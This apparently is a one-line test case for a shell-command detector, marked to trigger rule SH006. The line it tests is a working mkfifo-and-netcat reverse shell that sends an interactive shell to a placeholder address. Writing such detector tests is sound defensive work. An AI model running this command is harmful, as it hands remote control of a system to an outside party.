# expect: SH006
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 192.0.2.10 4444 > /tmp/f
